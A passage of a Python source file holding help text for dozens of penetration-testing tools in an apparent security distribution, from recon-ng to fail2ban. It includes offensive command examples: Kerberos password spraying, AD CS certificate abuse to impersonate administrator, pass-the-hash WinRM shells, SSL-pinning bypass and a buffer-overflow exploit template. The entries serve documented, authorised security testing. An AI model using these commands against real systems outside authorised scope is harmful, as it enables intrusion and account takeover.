  [recon-ng] modules load recon/domains-hosts/hackertarget
  [recon-ng] options set SOURCE example.com
  [recon-ng] run                              # results go into the workspace db
  [recon-ng] show hosts                       # review what has been gathered

Set API keys with `keys add <name> <value>`. Workspaces keep engagements apart.
Export with the reporting modules. Passive by default; mind which modules touch
the target directly.
Docs: https://github.com/lanmaster53/recon-ng/wiki""")

TOOLS["spiderfoot"] = dict(pkg="spiderfoot", run="spiderfoot", title="SpiderFoot — automated OSINT engine", oneliner="Runs 200+ OSINT modules from one seed (domain, IP, email, name).", body="""\
SpiderFoot automates OSINT: give it a seed and it correlates data across
hundreds of sources into a browsable graph of what it found.

  spiderfoot -l 127.0.0.1:5001                # start the web UI, then browse to it
  # In the UI: New Scan -> target example.com -> pick a use case -> Run
  spiderfoot -s example.com -t DOMAIN_NAME -m sfp_dnsresolve   # headless, one module
  spiderfoot -s example.com -q                # headless scan, quiet

Use-case presets range from passive-only to active. Keep it on passive for pure
OSINT. Free API keys unlock more sources. Great for breadth; verify specifics by
hand. Review findings in the web UI's graph and table views.
Docs: https://www.spiderfoot.net/documentation/""")

TOOLS["sherlock"] = dict(pkg="sherlock", title="Sherlock — hunt usernames across sites", oneliner="Checks a username against hundreds of social networks.", body="""\
Sherlock checks whether a username exists across hundreds of sites — useful for
building a picture of a person during authorised OSINT.

  sherlock johndoe                            # search one username everywhere
  sherlock johndoe janedoe                    # several at once
  sherlock --timeout 5 johndoe                # tighter timeout
  sherlock johndoe --csv                      # save results to CSV

It only reports where a public profile with that name exists; it does not log in
or access private data. Respect privacy and the engagement's scope — people are
people, not targets of convenience.
Docs: sherlock --help · https://github.com/sherlock-project/sherlock""")

# ============================ RECON (additions) ============================
TOOLS["arp-scan"] = dict(pkg="arp-scan", title="arp-scan — layer-2 host discovery", oneliner="Finds every live host on the local segment via ARP (very reliable).", body="""\
arp-scan sends ARP requests across the local network. Because ARP underlies IP
on a LAN, it finds hosts that ignore pings or block higher-level probes.

  sudo arp-scan --localnet                    # scan the whole local subnet
  sudo arp-scan -I eth0 192.168.1.0/24        # a specific interface and range
  sudo arp-scan --localnet --plain            # just IP + MAC, script-friendly

The MAC's vendor prefix hints at what each device is. Layer-2 only, so it works
only on networks you are directly attached to. Authorised local networks only.
Docs: man arp-scan""")

TOOLS["netdiscover"] = dict(pkg="netdiscover", title="netdiscover — active/passive ARP recon", oneliner="Discovers hosts by ARP, actively or by passively listening.", body="""\
netdiscover maps a local network with ARP, either actively sweeping or passively
watching traffic — handy when you want to stay quiet.

  sudo netdiscover -i eth0 -r 192.168.1.0/24  # active sweep of a range
  sudo netdiscover -i eth0 -p                 # passive: just listen, send nothing
  sudo netdiscover -i eth0                    # auto-detect common ranges

Passive mode is the stealthiest way to enumerate a segment you have landed on.
Local networks you are authorised to test only.
Docs: man netdiscover""")

TOOLS["onesixtyone"] = dict(pkg="onesixtyone", title="onesixtyone — fast SNMP scanner", oneliner="Sweeps hosts for SNMP with guessable community strings.", body="""\
onesixtyone blasts SNMP requests to find devices answering with common community
strings like 'public' — a classic source of free network intelligence.

  onesixtyone 192.168.1.0/24 public           # try 'public' across a range
  onesixtyone -c communities.txt 192.168.1.5  # a wordlist of community strings
  onesixtyone -i hosts.txt -c communities.txt # many hosts, many strings

A hit means the device leaks config over SNMP — follow up with snmpwalk
(net-snmp) to read it. Printers, switches and IoT are frequent offenders.
Docs: man onesixtyone""")

TOOLS["net-snmp"] = dict(pkg="net-snmp", run="snmpwalk", title="net-snmp (snmpwalk) — read SNMP data", oneliner="Walks a device's SNMP tree to dump its configuration and state.", body="""\
Once onesixtyone finds a device answering SNMP, snmpwalk (from net-snmp) reads
its management tree — often a goldmine: interfaces, routes, users, software.

  snmpwalk -v2c -c public 192.168.1.5         # walk everything (SNMPv2c)
  snmpwalk -v2c -c public 192.168.1.5 system  # just the system branch
  snmpwalk -v1 -c public 192.168.1.5 1.3.6.1.2.1.25.4.2.1.2   # running processes
  snmpget  -v2c -c public 192.168.1.5 sysDescr.0             # one value

SNMPv1/v2c community strings are sent in clear and often left at defaults. On
your own kit, this shows why SNMPv3 (authenticated) matters.
Docs: man snmpwalk · man snmpget""")

TOOLS["smtp-user-enum"] = dict(pkg="smtp-user-enum", title="smtp-user-enum — verify mail users", oneliner="Confirms which usernames a mail server accepts (VRFY/EXPN/RCPT).", body="""\
smtp-user-enum asks a mail server whether given usernames exist, using SMTP
commands that many servers answer too honestly.

  smtp-user-enum -M VRFY -U users.txt -t 10.0.0.5     # VRFY method
  smtp-user-enum -M RCPT -U users.txt -t 10.0.0.5     # RCPT TO method
  smtp-user-enum -M EXPN -u admin -t 10.0.0.5         # one user, EXPN

A confirmed user list feeds password spraying and phishing in an authorised
engagement. On your own server, it shows why VRFY/EXPN should be disabled.
Docs: smtp-user-enum -h""")

# ============================ WEB (additions) ============================
TOOLS["mitmproxy"] = dict(pkg="mitmproxy", title="mitmproxy — interactive HTTPS proxy", oneliner="A scriptable man-in-the-middle proxy for HTTP/HTTPS traffic.", body="""\
mitmproxy intercepts, inspects and rewrites HTTP/HTTPS — a terminal-driven
alternative to a GUI proxy, and scriptable for mobile and API testing.

  mitmproxy                                   # interactive TUI on :8080
  mitmweb                                     # same, in a browser UI
  mitmdump -w flows                           # headless, save traffic to a file
  mitmdump -s addon.py                        # run a Python intercept script

Point your browser or phone's proxy at it and install its CA cert to read HTTPS.
Invaluable for mobile app testing (see the mobile topic). Only proxy traffic you
are authorised to handle.
Docs: https://docs.mitmproxy.org/""")

TOOLS["dalfox"] = dict(pkg="dalfox", title="dalfox — fast XSS scanner", oneliner="Automated, parameter-aware cross-site-scripting scanner.", body="""\
dalfox finds and verifies XSS quickly, analysing each parameter's reflection
context and trying payloads that fit it.

  dalfox url https://site/search?q=test       # test one URL's parameters
  echo https://site/p?x=1 | dalfox pipe       # read targets from stdin
  dalfox file urls.txt                         # a list of URLs
  dalfox url https://site/?q=1 --blind https://your-collab   # blind XSS callback

Pair it with a content/param discovery tool to feed it endpoints. Always confirm
a hit by hand in the proxy before reporting. Authorised targets only.
Docs: https://github.com/hahwul/dalfox""")

TOOLS["wfuzz"] = dict(pkg="wfuzz", title="wfuzz — web content/parameter fuzzer", oneliner="Fuzzes any part of an HTTP request by substituting FUZZ.", body="""\
wfuzz replaces the keyword FUZZ anywhere in a request with each word from a list
— for directories, parameters, values, headers or auth.

  wfuzz -w words.txt http://site/FUZZ                       # directories
  wfuzz -w words.txt -u http://site/ -H "Host: FUZZ.site"   # vhosts
  wfuzz -w users.txt -w pass.txt -d "u=FUZZ&p=FUZ2Z" http://site/login
  wfuzz -w words.txt --hc 404 http://site/FUZZ              # hide 404s
  wfuzz -w words.txt --hw 950 http://site/FUZZ              # hide by word count

Filter noise with --hc/--hh/--hw/--hl (hide by code/chars/words/lines). ffuf is
a faster modern alternative; wfuzz is more flexible for odd request shapes.
Docs: https://wfuzz.readthedocs.io/""")

TOOLS["jwt-tool"] = dict(pkg="jwt-tool", run="jwt-tool", title="jwt_tool — test JSON Web Tokens", oneliner="Inspects, tampers with, signs and cracks JWTs.", body="""\
jwt_tool dissects JSON Web Tokens and tests the classic flaws: 'alg:none',
weak HMAC secrets, key confusion and claim tampering.

  jwt-tool <token>                            # decode and show the token
  jwt-tool <token> -T                         # interactive tamper mode
  jwt-tool <token> -X a                       # try the 'alg:none' bypass
  jwt-tool <token> -C -d "$PWD/words.txt"     # crack a weak HMAC secret
  jwt-tool <token> -S hs256 -p "secret"       # re-sign with a known key

The jwt-tool command runs from /usr/share/jwt-tool, so give files as absolute
paths ("$PWD/words.txt", not words.txt).

Use it to prove a server trusts a token it should reject. Confirm the forged
token is actually accepted by the app. Authorised targets only.
Docs: https://github.com/ticarpi/jwt_tool""")

TOOLS["dirsearch"] = dict(pkg="dirsearch", title="dirsearch — web path brute forcer", oneliner="Discovers hidden files and directories on a web server.", body="""\
dirsearch brute-forces web content with sensible defaults, extension handling
and clean reporting — a quick way to find admin panels, backups and old files.

  dirsearch -u https://site/                           # default wordlist
  dirsearch -u https://site/ -e php,bak,zip            # add extensions
  dirsearch -u https://site/ -w /usr/share/seclists/Discovery/Web-Content/common.txt
  dirsearch -u https://site/ -x 403,404                # exclude status codes
  dirsearch -u https://site/ -r                        # recurse into finds

Overlaps with gobuster/ffuf/feroxbuster — use whichever you like. Mind the load
you put on the target and stay in scope.
Docs: dirsearch -h · https://github.com/maurosoria/dirsearch""")

TOOLS["sslscan"] = dict(pkg="sslscan", title="sslscan — quick TLS configuration check", oneliner="Lists the protocols, ciphers and cert of a TLS service fast.", body="""\
sslscan connects to a TLS service and prints everything it supports — a fast way
to spot weak protocols (SSLv3, TLS 1.0), bad ciphers and expiring certs.

  sslscan site:443                            # full TLS report
  sslscan --no-failed site:443                # only accepted ciphers
  sslscan --show-certificate site:443         # certificate detail
  sslscan smtp.site:25 --starttls-smtp        # STARTTLS services

Weak TLS and expired/mismatched certs are legitimate findings. testssl.sh gives
a deeper, benchmarked report; sslscan is the quick look.
Docs: man sslscan""")

TOOLS["testssl.sh"] = dict(pkg="testssl.sh", run="testssl", title="testssl.sh — thorough TLS/SSL audit", oneliner="Deep, benchmarked testing of a TLS endpoint and its vulnerabilities.", body="""\
testssl.sh is a single script that exhaustively tests a TLS service: protocols,
ciphers, key exchange, certificate, and named vulnerabilities (Heartbleed,
ROBOT, etc.) with a clear pass/fail.

  testssl site:443                            # full audit
  testssl --fast site:443                     # quicker, fewer probes
  testssl -U site:443                         # test all known vulnerabilities
  testssl --jsonfile out.json site:443        # machine-readable report

The most complete TLS check you can run from the command line, and map its
findings straight into a report. Authorised targets only.
Docs: https://testssl.sh/doc/""")

TOOLS["sslyze"] = dict(pkg="sslyze", title="sslyze — fast programmatic TLS scanner", oneliner="Scriptable TLS analysis with machine-readable output.", body="""\
sslyze analyses a server's TLS configuration quickly and outputs structured
results — good for scripting across many hosts or into a pipeline.

  sslyze site:443                             # standard scan
  sslyze --mozilla_config=intermediate site:443   # grade vs Mozilla profile
  sslyze --json_out out.json site:443         # JSON for tooling
  sslyze --targets_in hosts.txt               # scan many hosts

Use it when you need TLS results as data; use testssl.sh when you want the
exhaustive human-readable audit. Authorised targets only.
Docs: https://nabla-c0d3.github.io/sslyze/documentation/""")

# ============================ ACTIVE DIRECTORY ============================
TOOLS["smbmap"] = dict(pkg="smbmap", title="smbmap — SMB share enumerator", oneliner="Lists SMB shares and your access to them across hosts.", body="""\
smbmap enumerates SMB shares and shows exactly what read/write access a given
account has — faster to triage than browsing each share by hand.

  smbmap -H 10.0.0.5                          # null-session share listing
  smbmap -u user -p pass -H 10.0.0.5          # with credentials
  smbmap -u user -p pass -H 10.0.0.5 -R share # recurse a share's contents
  smbmap -u user -p pass -H 10.0.0.5 -x 'ipconfig'   # exec (if admin)
  smbmap --host-file hosts.txt -u user -p pass       # sweep many hosts

The access column (READ/WRITE) tells you instantly where to look. Pair with
netexec for scale. Authorised domains only.
Docs: smbmap -h""")


TOOLS["kerbrute"] = dict(pkg="kerbrute", title="kerbrute — Kerberos user & password tool", oneliner="Enumerates valid AD users and sprays passwords via Kerberos, quietly.", body="""\
kerbrute uses Kerberos pre-auth to validate usernames and spray passwords
without generating the noisy Windows logon failure events other tools do.

  kerbrute userenum -d corp.local --dc 10.0.0.1 users.txt   # valid usernames
  kerbrute passwordspray -d corp.local --dc 10.0.0.1 users.txt 'Winter2026!'
  kerbrute bruteuser -d corp.local --dc 10.0.0.1 passwords.txt alice

Enumerate valid users first, then spray one careful password against them.
Respect the domain lockout policy — spraying too fast locks out real people.
Authorised engagements only.
Docs: https://github.com/ropnop/kerbrute""")

TOOLS["bloodhound-python"] = dict(pkg="bloodhound-python", title="bloodhound-python — AD graph collector", oneliner="Collects AD data from Linux for BloodHound's attack-path graph.", body="""\
bloodhound-python gathers users, groups, sessions, ACLs and trusts from a domain
over LDAP/SMB and writes JSON for the BloodHound UI, which then shows the
shortest paths to Domain Admin.

  bloodhound-python -u user -p pass -d corp.local -ns 10.0.0.1 -c All
  bloodhound-python -u user -p pass -d corp.local -ns 10.0.0.1 -c DCOnly  # quieter
  bloodhound-python -u user -p pass -d corp.local -ns 10.0.0.1 --zip

Load the JSON/zip into BloodHound (community edition) and run queries like
'shortest path to Domain Admins'. The graph is where AD engagements are won.
Needs a valid domain credential. Authorised domains only.
Docs: https://github.com/dirkjanm/BloodHound.py""")

TOOLS["ldapdomaindump"] = dict(pkg="python-ldapdomaindump", run="ldapdomaindump", title="ldapdomaindump — dump AD over LDAP", oneliner="Pulls users, groups and computers from AD into readable reports.", body="""\
ldapdomaindump authenticates to a Domain Controller over LDAP and dumps the
directory into HTML/JSON/CSV — a fast, offline-browsable picture of the domain.

  ldapdomaindump -u 'CORP\\user' -p pass 10.0.0.1          # dump to ./ (HTML+json)
  ldapdomaindump -u 'CORP\\user' -p pass -o out 10.0.0.1   # into a folder
  ldapdomaindump --no-json -u 'CORP\\user' -p pass 10.0.0.1

Open domain_users.html / domain_computers.html in a browser. Great for building
user lists and spotting privileged groups. Needs a domain credential.
Docs: https://github.com/dirkjanm/ldapdomaindump""")

TOOLS["certipy"] = dict(pkg="monodot-certipy", title="certipy — AD Certificate Services abuse", oneliner="Finds and abuses misconfigured AD CS certificate templates.", body="""\
AD Certificate Services (ADCS) is a common path to Domain Admin. certipy finds
vulnerable templates (the ESC1-ESC8 classes) and abuses them to get certificates
that authenticate as other users.

  certipy find -u user@corp.local -p pass -dc-ip 10.0.0.1 -vulnerable
  certipy req -u user@corp.local -p pass -ca CORP-CA -template VulnTemplate -upn administrator@corp.local
  certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1     # get a TGT / NT hash

`find -vulnerable` first; it names the exact ESC issue. Powerful and loud —
understand each step and stay in scope. Authorised domains only.
Docs: https://github.com/ly4k/Certipy""")

TOOLS["evil-winrm"] = dict(pkg="monodot-evil-winrm", title="evil-winrm — Windows Remote Management shell", oneliner="An interactive shell over WinRM once you have Windows credentials.", body="""\
evil-winrm gives a full interactive shell over WinRM (port 5985/5986) using a
password or an NT hash — the standard way to 'land' on a Windows box after you
have creds.

  evil-winrm -i 10.0.0.5 -u administrator -p 'Pass123!'
  evil-winrm -i 10.0.0.5 -u administrator -H <nt-hash>        # pass-the-hash
  # inside: upload file / download file / and `menu` for loaded scripts

Requires the account to be in Remote Management Users (admins are, by default).
Clean up anything you upload. Authorised engagements only.
Docs: https://github.com/Hackplayers/evil-winrm""")

# ============================ WIRELESS (additions) ============================
TOOLS["hcxdumptool"] = dict(pkg="hcxdumptool", title="hcxdumptool — capture WPA PMKID/handshakes", oneliner="Captures PMKID and handshakes from Wi-Fi for offline cracking.", body="""\
hcxdumptool captures the WPA key material (PMKID, EAPOL handshakes) that hashcat
then cracks — often without any connected client (PMKID). Your own AP only.

  sudo hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1
  # convert for hashcat (hcxtools):
  hcxpcapngtool -o hash.hc22000 dump.pcapng
  hashcat -m 22000 hash.hc22000 wordlist.txt

Put the adapter in monitor mode first. Capturing networks that are not yours is
interception — illegal. Test only an access point you own.
Docs: https://github.com/ZerBea/hcxdumptool""")

TOOLS["kismet"] = dict(pkg="kismet", title="Kismet — wireless detector & IDS", oneliner="Passively surveys Wi-Fi/Bluetooth and detects rogue devices.", body="""\
Kismet passively discovers wireless networks and clients, logs them, and can act
as a wireless intrusion-detection system — the survey tool before any active
Wi-Fi work, and a blue-team monitor in its own right.

  sudo kismet -c wlan0                        # capture on an interface (web UI follows)
  # then open the printed http://localhost:2501 UI to browse networks/clients

Passive by default: it listens, it does not transmit, which keeps it on the safe
side legally for surveying. Use it to map your own estate and spot rogue APs.
Docs: https://www.kismetwireless.net/docs/""")

# ============================ PRIVILEGE ESCALATION ============================
TOOLS["peass"] = dict(pkg="peass", run="linpeas", title="PEASS-ng (linpeas/winpeas) — privesc enumerator", oneliner="The standard scripts that find local privilege-escalation paths.", body="""\
PEASS-ng is linpeas.sh (Linux) and winPEAS (Windows): run-and-read scripts that
enumerate everything relevant to privilege escalation and highlight likely paths
in colour. monodot packages linPEAS only: the command 'linpeas', the script
/usr/share/peass/linPEAS/linpeas.sh, and static builds beside it.

  linpeas | tee linpeas.txt                    # check this machine
  linpeas -a                                   # all checks, thorough
  # on a target: copy /usr/share/peass/linPEAS/linpeas.sh over and run it there
  # Windows: winPEAS is not packaged; take it from the PEASS-ng release page

Read the output: red/yellow highlights are candidate paths (SUID, sudo, creds,
cron, kernel). Pick the safest one. Run it on hosts you are authorised to test.
Docs: https://github.com/peass-ng/PEASS-ng""")

TOOLS["linux-smart-enumeration"] = dict(pkg="linux-smart-enumeration", run="linux-smart-enumeration", title="lse.sh — Linux Smart Enumeration", oneliner="Leveled Linux privesc enumeration, quieter and more selective than linpeas.", body="""\
Linux Smart Enumeration (lse.sh) covers the same ground as linpeas but with
'levels' so you can start terse and only dig deeper where it matters.

  linux-smart-enumeration                      # level 0: key findings only
  linux-smart-enumeration -l 1                 # level 1: more detail
  linux-smart-enumeration -l 2                 # level 2: everything
  linux-smart-enumeration -i                   # non-interactive (for pipes)
  # on a target: copy /usr/share/linux-smart-enumeration/lse.sh over and run it

Start at level 0, confirm the interesting leads, then raise the level around
them. A good second opinion alongside linpeas. Authorised hosts only.
Docs: https://github.com/diego-treitos/linux-smart-enumeration""")

TOOLS["pspy"] = dict(pkg="pspy", run="pspy", title="pspy — watch processes without root", oneliner="Shows commands and cron jobs other users run, unprivileged.", body="""\
pspy snoops on process creation and scheduled tasks without needing root — the
fastest way to catch a privileged cron job or service that runs a file or path
you can write to.

  pspy                                         # watch live (most common)
  pspy -pf -i 1000                             # show cmdline+files, 1s interval
  # on a 64-bit target: copy /usr/bin/pspy over; 32-bit builds are on its
  # GitHub release page

Leave it running and watch for root running something on a timer. If that
something is writable by you, it is your path up. Authorised hosts only.
Docs: https://github.com/DominicBreuker/pspy""")

TOOLS["linux-exploit-suggester"] = dict(pkg="linux-exploit-suggester", run="linux-exploit-suggester", title="linux-exploit-suggester — kernel exploit matcher", oneliner="Matches a Linux host's kernel/OS to known privilege-escalation exploits.", body="""\
linux-exploit-suggester matches a kernel version against a list of public
privilege-escalation exploits. The packaged version is the original 2014 Perl
script: its list stops at the 2.6/3.x kernels, which makes it useful on old
CTF and lab boxes and silent on anything modern.

  linux-exploit-suggester                      # assess the current host
  linux-exploit-suggester -k 2.6.32            # assess a stated kernel version
  linux-exploit-suggester -k 3.2               # partial version: list everything
  # modern kernels: the newer les.sh (The-Z-Labs) is not packaged; fetch it
  # on your own machine from its GitHub page if you need it

Treat kernel exploits as a last resort — they crash boxes. Prefer the
misconfiguration paths that linpeas/lse find. Verify any suggested exploit in a
revertible VM before a real host. Authorised hosts only.
Docs: https://github.com/PenturaLabs/Linux_Exploit_Suggester""")

# ============================ REVERSING (additions) ============================
TOOLS["pwndbg"] = dict(pkg="pwndbg", run="gdb", title="pwndbg — GDB plugin for exploitation", oneliner="Turns GDB into a usable exploit-development and reversing environment.", body="""\
pwndbg is a GDB plugin that adds the context, heap, and exploitation helpers GDB
lacks. Once installed it loads automatically in gdb.

  gdb ./binary                                 # pwndbg loads; you get a rich prompt
  pwndbg> start                                # run to main, show context
  pwndbg> b *main+40                            # breakpoint at an address
  pwndbg> telescope $rsp 20                      # dereference the stack
  pwndbg> heap        / bins                     # inspect glibc heap state
  pwndbg> cyclic 200  / cyclic -l 0x6161...      # pattern create / find offset

Indispensable for pwn challenges and binary bugs. gef is a comparable
alternative — pick one. See the ctf and reversing guides.
Docs: https://github.com/pwndbg/pwndbg""")

TOOLS["gef"] = dict(pkg="gef", run="gdb", title="gef — GDB Enhanced Features", oneliner="A multi-arch GDB enhancement for exploiters and reverse engineers.", body="""\
gef is a single-file GDB plugin (pwndbg's main rival) with rich context, heap
analysis and exploit helpers, and strong multi-architecture support.

  gdb ./binary                                 # gef loads automatically
  gef> start
  gef> context                                  # registers, stack, code, in one view
  gef> pattern create 200   / pattern search <val>   # offset finding
  gef> vmmap                                     # memory layout
  gef> checksec                                  # mitigations on this binary

Use gef or pwndbg, not both at once. Great for ARM/MIPS targets too. See the
reversing and ctf guides.
Docs: https://hugsy.github.io/gef/""")

TOOLS["strace"] = dict(pkg="strace", title="strace — trace system calls", oneliner="Shows every system call a program makes — files, network, exec.", body="""\
strace reveals what a program actually asks the kernel to do: which files it
opens, what it reads, what it connects to. It turns a black box into a log.

  strace ./program                             # trace everything
  strace -f ./program                          # follow forked children
  strace -e trace=openat,read ./program        # only file ops
  strace -e trace=network ./program            # only network calls
  strace -p 1234                                # attach to a running PID
  strace -o trace.txt ./program                # save to a file

The quickest way to see why something fails ('what file can't it find?') or what
a suspicious binary touches. Analyse untrusted binaries in an isolated VM.
Docs: man strace""")

TOOLS["ltrace"] = dict(pkg="ltrace", title="ltrace — trace library calls", oneliner="Shows the library functions a program calls and their arguments.", body="""\
ltrace is strace's sibling for shared-library calls: it shows calls like
strcmp(), malloc() and getenv() with arguments — often exactly where a password
check or a hidden comparison happens.

  ltrace ./program                             # trace library calls
  ltrace -f ./program                          # follow children
  ltrace -e 'strcmp+strncmp' ./program         # only the calls you care about
  ltrace -S ./program                          # also show syscalls (like strace)

Watching a strcmp() against your input and a secret is a classic crackme shortcut.
Isolated VM for untrusted binaries.
Docs: man ltrace""")

TOOLS["upx"] = dict(pkg="upx", title="upx — executable packer/unpacker", oneliner="Packs/compresses executables; unpack them before reversing.", body="""\
UPX compresses executables behind a small self-extracting stub. Malware and CTF
binaries use it to hide their real code — if a binary looks tiny and opaque,
check for UPX and unpack it first.

  upx -d packed.bin -o unpacked.bin            # decompress (the important one)
  upx -l packed.bin                             # is it UPX-packed? show info
  upx -9 program                                # compress (legitimate use)

After `upx -d` you reverse the real program, not the stub. If `upx -d` refuses,
the packer header may be tampered — a sign someone is hiding something.
Docs: man upx""")

# ============================ CTF / EXPLOIT DEV ============================
TOOLS["python-pwntools"] = dict(pkg="python-pwntools", run="python", title="pwntools — CTF/exploit-dev framework", oneliner="The Python library for scripting binary and network exploits.", body="""\
pwntools is the standard Python toolkit for exploit development: connect to a
local binary or a remote service, pack addresses, build ROP chains, and automate
the whole attack.

  python -c 'from pwn import *; io=process("./vuln"); io.sendline(b"A"*72+p64(0xdeadbeef)); io.interactive()'

  # a typical exploit script:
  from pwn import *
  context.binary = e = ELF("./vuln")
  io = remote("chall.ctf", 1337)          # or process("./vuln") locally
  payload = b"A"*72 + p64(e.sym.win)
  io.sendline(payload); io.interactive()

Also ships CLI helpers: `pwn cyclic 200`, `pwn checksec ./vuln`, `pwn disasm`.
Develop locally, then point `remote()` at the challenge. CTF/lab targets only.
Docs: https://docs.pwntools.com/""")

TOOLS["rsactftool"] = dict(pkg="rsactftool", run="rsactftool", title="RsaCtfTool — attack weak RSA", oneliner="Recovers RSA private keys from weak or misused public keys.", body="""\
RsaCtfTool automates the textbook RSA attacks that appear in CTFs and, sometimes,
in badly configured real systems: tiny exponents, shared factors, close primes,
and known-vulnerable moduli.

  rsactftool --publickey key.pub --private            # try everything, print key
  rsactftool --publickey key.pub --uncipherfile ct.bin  # decrypt a file
  rsactftool -n <modulus> -e <exp> --uncipher <ciphertext>
  rsactftool --publickey key.pub --attack factordb,wiener,small_q

It queries factordb and runs many attacks automatically. A great teacher of why
RSA fails when keys are generated carelessly. CTF/own-key use only.
Docs: https://github.com/RsaCtfTool/RsaCtfTool""")

TOOLS["xortool"] = dict(pkg="xortool", title="xortool — analyse XOR ciphers", oneliner="Finds the key length and key of repeating-key XOR.", body="""\
xortool recovers the key of a repeating-key XOR — a staple of 'crypto' challenges
that are really just encoding.

  xortool ciphertext.bin                       # guess the key length
  xortool -l 8 -c 20 ciphertext.bin            # key length 8, 'space' is 0x20
  xortool -b -f ciphertext.bin                  # brute the most likely char

Give it the most common plaintext byte (often 0x20, space) and it recovers the
key and plaintext. For single-byte XOR, a quick script or CyberChef is simpler.
Docs: xortool -h""")

# ============================ MOBILE ============================
TOOLS["android-tools"] = dict(pkg="android-tools", run="adb", title="android-tools (adb) — talk to Android", oneliner="adb/fastboot: install, pull files, read logs, get a device shell.", body="""\
android-tools gives you adb (Android Debug Bridge) and fastboot — how you pull an
app and its data off a device or emulator for analysis.

  adb devices                                  # list connected devices/emulators
  adb shell                                     # a shell on the device
  adb pull /data/app/com.target.app/base.apk    # pull the APK to analyse
  adb shell pm list packages | grep target      # find the package name
  adb logcat                                     # live device logs
  adb install app.apk                            # sideload an app

Use it on an emulator or a device you own. The APK you pull goes to jadx/dex2jar
next. See the mobile guide.
Docs: man adb""")

TOOLS["jadx"] = dict(pkg="jadx", title="jadx — Android APK decompiler", oneliner="Turns an APK's bytecode back into readable Java, with a GUI.", body="""\
jadx decompiles Android apps to near-source Java — the first thing you do after
pulling an APK. It reveals hard-coded secrets, endpoints, debug flags and logic.

  jadx app.apk -d out/                         # decompile to a source tree
  jadx-gui app.apk                              # browse it interactively (search!)
  jadx --show-bad-code app.apk -d out/          # keep code that failed to decompile

In jadx-gui, search across the whole app for 'http', 'password', 'secret', api
keys. Read before you run anything. The app you analyse must be yours or in scope.
Docs: https://github.com/skylot/jadx""")

TOOLS["dex2jar"] = dict(pkg="dex2jar", run="d2j-dex2jar", title="dex2jar — Dalvik to Java bytecode", oneliner="Converts an APK's .dex to a .jar for Java tooling.", body="""\
dex2jar converts Android's Dalvik .dex into a standard .jar you can open in Java
decompilers and tools — a bridge when jadx stumbles or you prefer another viewer.

  d2j-dex2jar app.apk -o app.jar               # APK/dex -> jar
  # then open app.jar in a Java decompiler of your choice

Often you will just use jadx directly; reach for dex2jar when you want the .jar
for other Java tooling. Your own / in-scope apps only.
Docs: https://github.com/pxb1988/dex2jar""")

TOOLS["frida"] = dict(pkg="python-frida-tools", run="frida", title="Frida — dynamic instrumentation", oneliner="Hooks and rewrites a running app's functions live (bypass checks, dump data).", body="""\
Frida injects JavaScript into a running process to hook functions, change return
values and dump memory — the way you defeat root/SSL-pinning checks and watch an
app's real behaviour. The CLI tools come from python-frida-tools.

  frida-ps -U                                  # list processes on a USB device
  frida-trace -U -i "open" com.target.app       # trace calls to a function
  frida -U -f com.target.app -l hook.js --no-pause   # spawn with a hook script
  # hook.js: Interceptor.attach(Address, { onLeave(r){ r.replace(1) } })

Needs frida-server running on a rooted device/emulator you control. objection is
a higher-level front-end for common tasks. Your own / in-scope apps only.
Docs: https://frida.re/docs/""")

TOOLS["objection"] = dict(pkg="objection", title="objection — runtime mobile toolkit", oneliner="Frida-powered, menu-driven bypasses for Android/iOS apps.", body="""\
objection sits on top of Frida and gives ready-made commands for the common jobs
— no JavaScript required: disable SSL pinning, bypass root detection, dump
storage, and explore the app at runtime.

  objection -g com.target.app explore          # attach and open the console
  android sslpinning disable                    # inside: defeat cert pinning
  android root disable                           # defeat root detection
  android keystore list / android hooking list classes
  ios keychain dump                              # (iOS targets)

The fastest way to get a proxy working through a pinned app so you can see its
API traffic. Needs Frida on a device you control. Your own / in-scope apps only.
Docs: https://github.com/sensepost/objection/wiki""")

# ============================ FORENSICS (additions) ============================
TOOLS["testdisk"] = dict(pkg="testdisk", title="TestDisk — partition & file recovery", oneliner="Recovers lost partitions and undeletes files (with PhotoRec).", body="""\
TestDisk repairs lost/damaged partition tables and recovers deleted files; its
companion PhotoRec carves files by signature even when the filesystem is gone.

  sudo testdisk                                # interactive: analyse a disk/image
  sudo testdisk disk.img                        # work on a forensic image
  sudo photorec disk.img                        # signature-based file carving

Always work on a copy of the evidence, never the original (see the forensics
guide). TestDisk for partition/filesystem repair, PhotoRec for raw carving.
Docs: https://www.cgsecurity.org/wiki/TestDisk""")

TOOLS["bulk-extractor"] = dict(pkg="bulk-extractor", run="bulk_extractor", title="bulk_extractor — pull features from images", oneliner="Scans a disk/memory image for emails, URLs, cards, and more.", body="""\
bulk_extractor rips through a disk or memory image and extracts features — email
addresses, URLs, credit-card numbers, domains — without parsing the filesystem,
so it finds data in deleted and unallocated space too.

  bulk_extractor -o out/ disk.img              # scan an image into out/
  bulk_extractor -o out/ -E email memory.raw   # only the email scanner
  # results: out/email.txt, out/url.txt, out/ccn.txt, ...

A fast triage pass that tells you where to look in depth with sleuthkit. Work on
a hashed copy of the evidence. Authorised investigations only.
Docs: man bulk_extractor""")

# ============================ DEFENSE (additions) ============================
TOOLS["rkhunter"] = dict(pkg="rkhunter", title="rkhunter — rootkit & local threat scanner", oneliner="Checks a Linux system for rootkits, backdoors and local anomalies.", body="""\
rkhunter scans for known rootkits, suspicious files, wrong permissions and
changed binaries — a scheduled sanity check for your own hosts.

  sudo rkhunter --update                       # refresh its databases
  sudo rkhunter --propupd                       # baseline current file properties
  sudo rkhunter -c --sk                         # run all checks, no key-presses
  sudo rkhunter -c --rwo                        # report warnings only

Run --propupd only on a known-clean system, so later runs can detect change.
Pair with chkrootkit for a second opinion and aide for file integrity.
Docs: man rkhunter""")

TOOLS["aide"] = dict(pkg="aide", title="AIDE — file integrity checker", oneliner="Baselines the filesystem and detects any later tampering.", body="""\
AIDE (Advanced Intrusion Detection Environment) records a cryptographic baseline
of your files, then tells you exactly what changed since — the core of detecting
a quiet intruder.

  sudo aide --init                             # build the baseline database
  sudo mv /var/lib/aide/aide.db.new.gz /var/lib/aide/aide.db.gz
  sudo aide --check                             # compare now vs baseline
  sudo aide --update                            # re-baseline after intended changes

Keep the baseline database somewhere the attacker cannot edit (offline/read-only),
or they will just update it too. Schedule --check and alert on surprises.
Docs: man aide""")

TOOLS["fail2ban"] = dict(pkg="fail2ban", run="fail2ban-client", title="fail2ban — ban brute-forcers", oneliner="Watches logs and firewalls out IPs that fail auth repeatedly.", body="""\
fail2ban reads service logs and bans IP addresses that trip a rule — the standard
defence against online password guessing against SSH, web logins and more.

